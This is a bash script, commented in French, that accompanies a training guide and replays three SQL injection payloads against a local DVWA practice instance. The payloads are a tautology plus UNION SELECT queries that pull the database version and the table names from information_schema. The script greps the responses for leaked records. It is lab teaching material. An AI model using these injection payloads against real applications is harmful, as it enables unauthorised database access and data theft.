#!/usr/bin/env bash
# Guide § 5 et 6 — rejouer les charges SQL Injection dans une session DVWA ouverte.
# Niveau Low : formulaire libre. Niveau Medium : même requête interceptée par ZAP
# (ou rejouée ici avec un cookie de session positionné sur security=medium).
# Aucun identifiant n'est stocké : fournir le cookie via DVWA_COOKIE.
set -euo pipefail

: "${DVWA_COOKIE:?Definir DVWA_COOKIE (ex. 'PHPSESSID=...; security=low') depuis le navigateur}"
DVWA_URL="${DVWA_URL:-http://127.0.0.1/DVWA}"

for payload in \
  "%' or '1'='1'" \
  "%' or 0=0 union select null, version() #" \
  "%' and 1=0 union select null, table_name from information_schema.tables #"
do
  echo "=== Requête SQLi : ${payload}"
  curl -sS -b "${DVWA_COOKIE}" --get \
    --data-urlencode "id=${payload}" \
    --data-urlencode "Submit=Submit" \
    "${DVWA_URL}/vulnerabilities/sqli/" \
    | grep -Eo '<pre>[^<]+|First name: [^<]+|Surname: [^<]+' | head -12 || true
done
